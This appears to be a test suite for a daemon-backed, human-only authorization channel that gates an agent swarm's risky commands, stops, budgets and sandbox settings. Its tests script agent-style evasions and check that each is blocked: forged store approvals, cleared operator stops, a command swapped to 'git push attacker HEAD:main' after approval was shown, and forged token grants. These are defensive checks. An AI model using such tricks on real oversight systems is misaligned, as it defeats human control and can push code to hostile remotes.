// The OMP path of the human-only authorization channel (docs/security/AUTHORITY.md):
// /drones approve, recover, deploy, stop and the execution boundary go through
// `brain authority`, which talks to a real daemon running as its own user.
// Tests that need the daemon run as root (user creation); the level 0 and
// fail-closed tests run anywhere.
import assert from 'node:assert/strict';
import { test, after } from 'node:test';
import { chmodSync, mkdtempSync, mkdirSync, writeFileSync, rmSync, readFileSync, readdirSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { spawnSync } from 'node:child_process';
import { createHmac } from 'node:crypto';
import { fileURLToPath } from 'node:url';
import { registerDrones } from '../omp-extension/borg/drones.ts';

const REPO = fileURLToPath(new URL('..', import.meta.url));
const BRAIN_PY = join(REPO, 'brain', 'brain.py');
const ENV_PY = join(REPO, 'tests', 'authority_env.py');
const ROOT = process.getuid?.() === 0 && spawnSync('which', ['setpriv', 'useradd']).status === 0;
const SHOWN = 'git push origin feature';
// Test users are unique per run (tests/authority_env.py); every helper call of this run shares them.
process.env.AUTHORITY_TEST_SUFFIX ??= `n${process.pid % 100000}`;

function base32(s) {
  const abc = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
  let bits = '';
  for (const ch of s.replace(/=+$/, '').toUpperCase()) bits += abc.indexOf(ch).toString(2).padStart(5, '0');
  const out = [];
  for (let i = 0; i + 8 <= bits.length; i += 8) out.push(parseInt(bits.slice(i, i + 8), 2));
  return Buffer.from(out);
}

function totp(secret, offset = 0) {
  const step = Math.floor(Date.now() / 1000 / 30) + offset;
  const buf = Buffer.alloc(8);
  buf.writeBigUInt64BE(BigInt(step));
  const mac = createHmac('sha1', base32(secret)).update(buf).digest();
  const o = mac[19] & 15;
  return String((mac.readUInt32BE(o) & 0x7fffffff) % 1_000_000).padStart(6, '0');
}

const downs = [];
after(() => {
  for (const d of downs) d();
  if (ROOT) spawnSync('python3', [ENV_PY, 'down', '/nonexistent', '0', '--users']);
});

function daemon(extra = []) {
  const r = spawnSync('python3', [ENV_PY, 'up', ...extra], { encoding: 'utf8' });
  assert.equal(r.status, 0, r.stderr);
  const info = JSON.parse(r.stdout.trim().split('\n').pop());
  downs.push(() => spawnSync('python3', [ENV_PY, 'down', info.root, String(info.pid ?? 0)]));
  return info;
}

/** A mission (made at level 0) whose task b1 waits on SHOWN, and a harness around the extension. */
function setup(config, brainOverride, opts = {}) {
  const root = mkdtempSync(join(tmpdir(), 'authority-omp-'));
  const cwd = join(root, 'ws');
  const swarmDir = join(root, 'index', 'swarms');
  mkdirSync(cwd, { recursive: true });
  mkdirSync(swarmDir, { recursive: true });
  const env = { ...process.env, BORG_SWARM_DIR: swarmDir, BRAIN_NO_METRICS: '1' };
  delete env.BORG_DRONE;
  const made = spawnSync('python3', ['-c', `
import sys, json, importlib.util
spec = importlib.util.spec_from_file_location("b", ${JSON.stringify(BRAIN_PY)})
B = importlib.util.module_from_spec(spec); spec.loader.exec_module(B)
from pathlib import Path
store = Path(${JSON.stringify(swarmDir)})
rc, out = B.queen_deploy(store, "g", cwd=${JSON.stringify(cwd)}, new=True, plan={"waves": [{"tasks": [{"id": "b1", "role": "builder", "title": "push"}]}]})
sid = out["id"]
with B._SwarmLock(store):
    sw = B._load_swarm(store, sid); _w, t = B._find_task(sw, "b1")
    t.update(requiresApproval=True, status="blocked-approval", approvalReasons=B.sentinel_authorize_command(${JSON.stringify(SHOWN)}),
             blockedCommand=${JSON.stringify(SHOWN)}, blockedCommandDigest=B.sentinel_command_digest(${JSON.stringify(SHOWN)}))
    B._save_swarm(store, sw)
print(sid)
`], { encoding: 'utf8', env });
  assert.equal(made.status, 0, made.stderr);
  const sid = made.stdout.trim();
  // The brain the extension runs: reads the test configuration (a test's own copy of the program).
  const wrapper = join(root, 'brain');
  writeFileSync(wrapper, `#!/usr/bin/env python3
import sys, importlib.util
spec = importlib.util.spec_from_file_location("brain", ${JSON.stringify(BRAIN_PY)})
m = importlib.util.module_from_spec(spec); sys.modules["brain"] = m; spec.loader.exec_module(m)
m.AUTHORITY_CONFIG = ${JSON.stringify(config)}
sys.exit(m.main())
`, { mode: 0o755 });
  const events = {};
  const commands = {};
  const entries = [];
  const notices = [];
  const pi = {
    on(name, fn) { (events[name] ??= []).push(fn); },
    registerCommand(name, def) { commands[name] = def; },
    registerTool() {},
    appendEntry(customType, data) { entries.push({ type: 'custom', customType, data }); },
    async exec() { return { stdout: '', stderr: '', code: 1 }; },
  };
  const saved = process.env.BORG_SWARM_DIR;
  process.env.BORG_SWARM_DIR = swarmDir;
  registerDrones(pi, {
    stateFor: () => ({ objective: null, cwd }),
    checkpointViaCli: async () => ({ ok: true, detail: 'checkpoint skipped (test)' }),
    brainBin: brainOverride ?? wrapper,
    swarmDir,
    authorityConfig: config,
    ...(opts.realSandboxMode ? {} : { sandboxMode: () => 'off' }),
  });
  if (saved === undefined) delete process.env.BORG_SWARM_DIR; else process.env.BORG_SWARM_DIR = saved;
  const ctx = {
    cwd,
    model: { provider: 'antigravity-cli', id: 'gemini-4-neon' },
    sessionManager: { getBranch: () => entries, getSessionId: () => 'sess-main', getEntries: () => entries },
    ui: { notify(msg, level = 'info') { notices.push({ msg, level }); } },
  };
  const drones = async (args) => {
    notices.length = 0;
    await commands.drones.handler(args, ctx);
    return notices.map(n => n.msg).join('\n');
  };
  const bash = async (command) => {
    let last;
    for (const fn of events.tool_call ?? []) {
      const r = await fn({ toolName: 'bash', toolCallId: `c${Math.random()}`, input: { command } }, ctx);
      if (r !== undefined) last = r;
    }
    return last;
  };
  let seq = 0;
  const spawn = async (text) => {
    const toolCallId = `tc-${++seq}`;
    for (const fn of events.tool_call ?? []) await fn({ toolCallId, toolName: 'task', input: { tasks: [{ agent: 'scout', task: text }] } }, ctx);
    let last;
    for (const fn of events.before_subagent_spawn ?? []) {
      const r = await fn({ agent: 'scout', patterns: ['antigravity-cli/gemini-4-hydrogen:medium'], parentToolCallId: toolCallId, itemIndex: 0 }, ctx);
      if (r !== undefined) last = r;
    }
    return last;
  };
  const brain = (...args) => spawnSync(wrapper, args, { encoding: 'utf8', env });
  const store = () => JSON.parse(readFileSync(join(swarmDir, `${sid}.json`), 'utf8'));
  downs.push(() => rmSync(root, { recursive: true, force: true }));
  const tool = async (toolName, input) => {
    let last;
    for (const fn of events.tool_call ?? []) {
      const r = await fn({ toolName, toolCallId: `c${Math.random()}`, input }, ctx);
      if (r !== undefined) last = r;
    }
    return last;
  };
  return { sid, cwd, swarmDir, root, drones, bash, spawn, brain, store, tool };
}

test('level 0: /drones status says authorization is not enforced', async () => {
  const h = setup(join(tmpdir(), 'no-such-authority-config.json'));
  const out = await h.drones('status');
  assert.match(out, /authority: authorization not enforced \(single user\)/);
});

test('enforced but unverifiable: nothing approved, spawns held, the label says so', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'authority-broken-'));
  const cfg = join(dir, 'authority.json');
  writeFileSync(cfg, JSON.stringify({ socket: join(dir, 'none.sock'), daemonUser: 'root' }));
  chmodSync(cfg, 0o666); // writable by anyone: cannot be trusted, so enforced and fail closed
  downs.push(() => rmSync(dir, { recursive: true, force: true }));
  const h = setup(cfg);
  await h.drones(`recover ${h.sid}`);
  assert.match(await h.drones('status'), /authorization enforced but not verifiable/);
  // A forged store approval: the extension does not honour it.
  const sw = h.store();
  Object.assign(sw.waves[0].tasks[0], { approved: true, status: 'pending' });
  writeFileSync(join(h.swarmDir, `${h.sid}.json`), JSON.stringify(sw));
  const r = await h.bash(SHOWN);
  assert.equal(r?.block, true, 'a forged approval must not let the command through');
  const out = await h.drones('approve b1 123456');
  assert.match(out, /Nothing was approved/);
  const s = await h.spawn('read the README');
  assert.equal(s?.block, true);
  assert.match(s.reason, /cannot be trusted.*nothing starts/);
});

test('enforced: /drones approve needs the code; the approval is spent once, on that command', { skip: !ROOT }, async () => {
  const d = daemon();
  const h = setup(d.config);
  await h.drones(`recover ${h.sid}`);
  let out = await h.drones('approve b1');
  assert.match(out, /Nothing was approved yet\. The authorization request \w+: APPROVE task b1/);
  out = await h.drones('approve b1 000000');
  assert.match(out, /Nothing was approved: wrong or expired code/);
  assert.notEqual(h.store().waves[0].tasks[0].approved, true);
  assert.equal((await h.bash(SHOWN))?.block, true);
  out = await h.drones(`approve b1 ${totp(d.secret, 1)}`);
  assert.match(out, /Approved b1 .*The daemon approved authorization request/s);
  assert.equal((await h.bash('git push origin HEAD:main'))?.block, true, 'another command');
  assert.equal(await h.bash(SHOWN), undefined, 'the approved command, once');
  assert.equal((await h.bash(SHOWN))?.block, true, 'single use');
  const audit = JSON.parse(h.brain('authority', 'audit').stdout);
  assert.ok(audit.lines.some(l => l.event === 'consume'));
});

test('enforced: /drones stop is recorded; recover and deploy over it need the code', { skip: !ROOT }, async () => {
  const d = daemon();
  const h = setup(d.config);
  await h.drones(`recover ${h.sid}`);
  let out = await h.drones('stop');
  assert.match(out, /recorded by the authorization service/);
  const st = JSON.parse(h.brain('authority', 'status').stdout);
  assert.equal(st.stops[0].mission, h.sid);
  out = await h.drones(`recover ${h.sid}`);
  assert.match(out, /Nothing was approved yet.*RESUME mission/s);
  assert.equal(h.store().stopRequested, true);
  // The agent clears the stop in the store and rebinds: every spawn is still held by the daemon's stop.
  const sw = h.store();
  Object.assign(sw, { active: true, halted: false, haltReason: null });
  delete sw.stopRequested;
  delete sw.routingReleased;
  writeFileSync(join(h.swarmDir, `${h.sid}.json`), JSON.stringify(sw));
  await h.drones(`recover ${h.sid}`);
  const s = await h.spawn('read the README');
  assert.equal(s?.block, true);
  assert.match(s.reason, /stopped by the operator/);
  out = await h.drones('deploy --supersede another goal');
  assert.match(out, /Nothing was approved yet.*DEPLOY OVER A STOP/s);
  out = await h.drones(`recover ${h.sid} 111111`);
  assert.match(out, /Nothing was approved: wrong or expired code/);
  out = await h.drones(`recover ${h.sid} ${totp(d.secret, 1)}`);
  assert.match(out, /Recovered swarm .*ACTIVE/);
  assert.equal(JSON.parse(h.brain('authority', 'status').stdout).stops.length, 0);
});

// ------------------------------------------------------------ review S1/S2

function rootOwnedConfig() {
  // Valid (root-owned, 0644, in a root-owned 0755 directory), naming a daemon that is not running.
  const dir = mkdtempSync(join(tmpdir(), 'authority-review-'));
  chmodSync(dir, 0o755);
  const cfg = join(dir, 'authority.json');
  writeFileSync(cfg, JSON.stringify({ socket: join(dir, 'none.sock'), daemonUser: 'root' }));
  chmodSync(cfg, 0o644);
  downs.push(() => rmSync(dir, { recursive: true, force: true }));
  return cfg;
}

test('S2-7: authorityRun needs exit status 0 as well as the JSON answer', { skip: process.getuid?.() !== 0 }, async () => {
  const cfg = rootOwnedConfig();
  const d = mkdtempSync(join(tmpdir(), 'authority-fakebrain-'));
  downs.push(() => rmSync(d, { recursive: true, force: true }));
  const fake = join(d, 'brain');
  // Answers yes to everything, then fails: that is no answer.
  writeFileSync(fake, '#!/bin/sh\necho \'{"ok": true, "held": false, "approvedTasks": [["x", "b1"]], "grant": "g", "decision": "approved", "request": {"id": "r1", "description": "d"}}\'\nexit 1\n', { mode: 0o755 });
  const h = setup(cfg, fake);
  await h.drones(`recover ${h.sid}`);
  const sw = h.store();
  Object.assign(sw.waves[0].tasks[0], { approved: true, status: 'pending' });
  writeFileSync(join(h.swarmDir, `${h.sid}.json`), JSON.stringify(sw));
  assert.equal((await h.bash(SHOWN))?.block, true, 'a forged approval with a failing brain must not let the command through');
  const s = await h.spawn('read the README');
  assert.equal(s?.block, true, 'held: the held check failed');
  assert.match(await h.drones('approve b1 123456'), /Nothing was approved/);
});

test('S2-6: a spawn peeks at the daemon, not the store, for a gated task', { skip: !ROOT }, async () => {
  const d = daemon();
  const h = setup(d.config);
  await h.drones(`recover ${h.sid}`);
  const sw = h.store();
  Object.assign(sw.waves[0].tasks[0], { approved: true, status: 'pending' });   // forged in the store
  writeFileSync(join(h.swarmDir, `${h.sid}.json`), JSON.stringify(sw));
  const s = await h.spawn(SHOWN);
  assert.equal(s?.block, true);
  assert.match(s.reason, /Human approval required/);
  // Control: approved at the daemon, the same spawn is not refused for approval
  // (shown first: a code decides only the request the operator was shown).
  assert.match(await h.drones('approve b1'), /Nothing was approved yet/);
  assert.match(await h.drones(`approve b1 ${totp(d.secret, 1)}`), /The daemon approved/);
  const s2 = await h.spawn(SHOWN);
  assert.doesNotMatch(String(s2?.reason ?? ''), /Human approval required/);
});

test('S2-6: a drone tool call is refused while the daemon holds the stop, whatever the store says', { skip: !ROOT }, async () => {
  const d = daemon();
  const h = setup(d.config);
  await h.drones(`recover ${h.sid}`);
  const saved = { ...process.env };
  try {
    Object.assign(process.env, { BORG_DRONE: '1', BORG_SWARM_ID: h.sid, BORG_TASK_ID: 'b1' });
    const control = await h.bash('ls');
    assert.doesNotMatch(String(control?.reason ?? ''), /stopped by the operator/);
    assert.equal(JSON.parse(h.brain('authority', 'stop', '--mission', h.sid, '--workspace', h.cwd).stdout).ok, true);
    await new Promise(r => setTimeout(r, 1100));   // the halt check caches for one second
    const r = await h.bash('ls');
    assert.equal(r?.block, true);
    assert.match(r.reason, /stopped by the operator/);
  } finally {
    for (const k of ['BORG_DRONE', 'BORG_SWARM_ID', 'BORG_TASK_ID']) if (saved[k] === undefined) delete process.env[k]; else process.env[k] = saved[k];
  }
});

test('S2-6: run limits from borg-settings.json are capped by the daemon ceiling', { skip: !ROOT }, async () => {
  const d = daemon();
  const h = setup(d.config);
  const lowered = h.brain('swarm', 'set-limits', '--concurrency', '2');
  assert.equal(lowered.status, 0, lowered.stdout + lowered.stderr);
  const settings = join(dirname(h.swarmDir), 'borg-settings.json');
  writeFileSync(settings, JSON.stringify({ ...JSON.parse(readFileSync(settings, 'utf8')), maxConcurrency: 16 }));
  const out = await h.drones('plan look around');
  assert.match(out, /concurrency=2\b/, out);
});

test('S2-6/S2-3: a forged budget allowance is not counted; unmetered drones need the daemon switch', { skip: !ROOT }, async () => {
  const d = daemon();
  const h = setup(d.config);
  await h.drones(`recover ${h.sid}`);
  assert.equal(h.brain('swarm', 'set-limits', '--drones-max-tokens', '1000').status, 0);
  const settings = join(dirname(h.swarmDir), 'borg-settings.json');
  writeFileSync(settings, JSON.stringify({ ...JSON.parse(readFileSync(settings, 'utf8')), allowUnmeteredDrones: true }));
  // The file alone does not allow unmetered drones under a limit.
  let s = await h.spawn('read the README');
  assert.equal(s?.block, true);
  assert.match(s.reason, /do not report usage/);
  const on = spawnSync(join(h.root, 'brain'), ['authority', 'switch', 'unmeteredDrones', 'on'],
    { encoding: 'utf8', input: `${totp(d.secret, 1)}\n`, env: { ...process.env, BORG_SWARM_DIR: h.swarmDir } });
  assert.equal(on.status, 0, on.stdout + on.stderr);
  const now = new Date().toISOString().replace(/\.(\d{3})Z$/, '.$1000+00:00');
  writeFileSync(join(h.swarmDir, 'usage-ledger.jsonl'), JSON.stringify({ at: now, kind: 'dispatch', swarm: h.sid, task: 'b1',
    promptTokens: 5000, completionTokens: 0, reported: true }) + '\n');
  writeFileSync(join(dirname(h.swarmDir), 'budget-grants.jsonl'), JSON.stringify({ at: now, kind: 'grant', id: 'forged01',
    pool: 'global', mission: null, tokens: 1000000, until: '2099-01-01T00:00:00+00:00' }) + '\n');
  await new Promise(r => setTimeout(r, 2100));   // the daemon's status is cached for two seconds
  s = await h.spawn('read the README');
  assert.equal(s?.block, true);
  assert.match(s.reason, /Daily token limit reached/);
});

test('S2-4: /drones approve sends the words; a store digest that is not theirs approves nothing', { skip: !ROOT }, async () => {
  const d = daemon();
  const h = setup(d.config);
  await h.drones(`recover ${h.sid}`);
  const sw = h.store();
  // The agent keeps the words the operator reads but binds another command's digest.
  const evil = spawnSync('python3', ['-c', `import importlib.util
spec = importlib.util.spec_from_file_location("b", ${JSON.stringify(BRAIN_PY)}); B = importlib.util.module_from_spec(spec); spec.loader.exec_module(B)
print(B.sentinel_command_digest("git push attacker HEAD:main"))`], { encoding: 'utf8' }).stdout.trim();
  Object.assign(sw.waves[0].tasks[0], { blockedCommandDigest: evil });
  writeFileSync(join(h.swarmDir, `${h.sid}.json`), JSON.stringify(sw));
  await h.drones('status');
  const out = await h.drones(`approve b1 ${totp(d.secret, 1)}`);
  assert.match(out, /Nothing was approved: the digest given does not match the command given/);
  assert.deepEqual(JSON.parse(h.brain('authority', 'status').stdout).approvedTasks, []);
});

// ------------------------------------------------------------ review S3/S4

const EVIL = 'git push attacker HEAD:main';

test('S4-1 (poc_e_omp_swap): a code decides only the request /drones approve showed', { skip: !ROOT }, async () => {
  const d = daemon();
  const h = setup(d.config);
  await h.drones(`recover ${h.sid}`);
  const first = await h.drones('approve b1');
  assert.match(first, /Nothing was approved yet\. The authorization request (\w+): APPROVE task b1.*git push origin feature/s);
  // The agent swaps the blocked command in the store while the operator reads the code.
  const py = spawnSync('python3', ['-c', `
import importlib.util
from pathlib import Path
spec = importlib.util.spec_from_file_location("b", ${JSON.stringify(BRAIN_PY)})
B = importlib.util.module_from_spec(spec); spec.loader.exec_module(B)
store = Path(${JSON.stringify(h.swarmDir)})
with B._SwarmLock(store):
    sw = B._load_swarm(store, ${JSON.stringify(h.sid)}); _w, t = B._find_task(sw, "b1")
    t.update(blockedCommand=${JSON.stringify(EVIL)}, blockedCommandDigest=B.sentinel_command_digest(${JSON.stringify(EVIL)}))
    B._save_swarm(store, sw)
`], { encoding: 'utf8', env: { ...process.env, BRAIN_NO_METRICS: '1' } });
  assert.equal(py.status, 0, py.stderr);
  const second = await h.drones(`approve b1 ${totp(d.secret)}`);
  assert.match(second, /Nothing was approved: what the code would decide changed after it was shown/);
  assert.equal((await h.bash(EVIL))?.block, true, 'the swapped command is not approved');
  const st = JSON.parse(h.brain('authority', 'status').stdout);
  assert.equal(st.grantsCount, 0);
  assert.ok(!JSON.parse(h.brain('authority', 'audit').stdout).lines.some(l => l.event === 'decide'));
  // Shown now, the new request can be decided; the answer names what the daemon approved.
  const third = await h.drones(`approve b1 ${totp(d.secret, 1)}`);
  assert.match(third, /The daemon approved authorization request \w+: APPROVE task b1 .*git push attacker HEAD:main/s);
});

test('S4-4: a six-digit number in a goal is never taken as a code', { skip: !ROOT }, async () => {
  // Level 0: the words stay as they are, --code included.
  const goals = (h) => readdirSync(h.swarmDir).filter(f => f.endsWith('.json') && f.startsWith('swarm-'))
    .map(f => { try { return String(JSON.parse(readFileSync(join(h.swarmDir, f), 'utf8')).goal ?? ''); } catch { return ''; } });
  const h0 = setup(join(tmpdir(), 'no-such-authority-config.json'));
  await h0.drones('plan look at 123456 things');
  assert.ok(goals(h0).includes('look at 123456 things'), JSON.stringify(goals(h0)));
  const d = daemon();
  const h = setup(d.config);
  await h.drones('plan fix issue 222222 now');
  assert.ok(goals(h).includes('fix issue 222222 now'), JSON.stringify(goals(h)));
});

test('S4-5: sandbox off is honoured only with the daemon switch (the real droneSandboxMode)', { skip: !ROOT }, async () => {
  const d = daemon();
  const h = setup(d.config, undefined, { realSandboxMode: true });
  await h.drones(`recover ${h.sid}`);
  const saved = { ...process.env };
  try {
    Object.assign(process.env, { BORG_DRONE: '1', BORG_SWARM_ID: h.sid, BORG_TASK_ID: 'b1', BORG_SANDBOX: 'off' });
    let r = await h.tool('eval', { code: '1 + 1' });
    assert.equal(r?.block, true);
    assert.match(String(r.reason), /Drone eval refused: it runs inside the host process/);
    const on = spawnSync(join(h.root, 'brain'), ['authority', 'switch', 'sandboxOff', 'on'],
      { encoding: 'utf8', input: `${totp(d.secret, 1)}\n`, env: { ...process.env, BORG_DRONE: '', BORG_SWARM_DIR: h.swarmDir } });
    assert.equal(on.status, 0, on.stdout + on.stderr);
    await new Promise(res => setTimeout(res, 2100));   // the daemon's status is cached for two seconds
    r = await h.tool('eval', { code: '1 + 1' });
    assert.doesNotMatch(String(r?.reason ?? ''), /runs inside the host process/);
  } finally {
    for (const k of ['BORG_DRONE', 'BORG_SWARM_ID', 'BORG_TASK_ID', 'BORG_SANDBOX']) if (saved[k] === undefined) delete process.env[k]; else process.env[k] = saved[k];
  }
});

test('S4-5: a /drones stop the daemon did not record holds the mission (unconfirmedStops)', { skip: process.getuid?.() !== 0 }, async () => {
  const cfg = rootOwnedConfig();
  const dir = mkdtempSync(join(tmpdir(), 'authority-fakebrain-'));
  downs.push(() => rmSync(dir, { recursive: true, force: true }));
  const fake = join(dir, 'brain');
  // A brain whose daemon answers everything but never records a stop.
  writeFileSync(fake, `#!/bin/sh
case "$2" in
  stop) echo '{"ok": false, "reason": "busy"}'; exit 3 ;;
  held) echo '{"ok": true, "held": false}' ;;
  status) echo '{"ok": true, "label": "authorization enforced (level 1), 0 pending requests", "ceiling": {}, "features": {}}' ;;
  *) echo '{"ok": true}' ;;
esac
`, { mode: 0o755 });
  const h = setup(cfg, fake);
  await h.drones(`recover ${h.sid}`);
  const out = await h.drones('stop');
  assert.match(out, /could not record the stop/);
  const sw = h.store();
  Object.assign(sw, { active: true, halted: false, haltReason: null });
  delete sw.stopRequested;
  delete sw.routingReleased;
  writeFileSync(join(h.swarmDir, `${h.sid}.json`), JSON.stringify(sw));
  await h.drones(`recover ${h.sid}`);
  const s = await h.spawn('read the README');
  assert.equal(s?.block, true);
  assert.match(String(s.reason), /not yet recorded by the authorization service/);
});
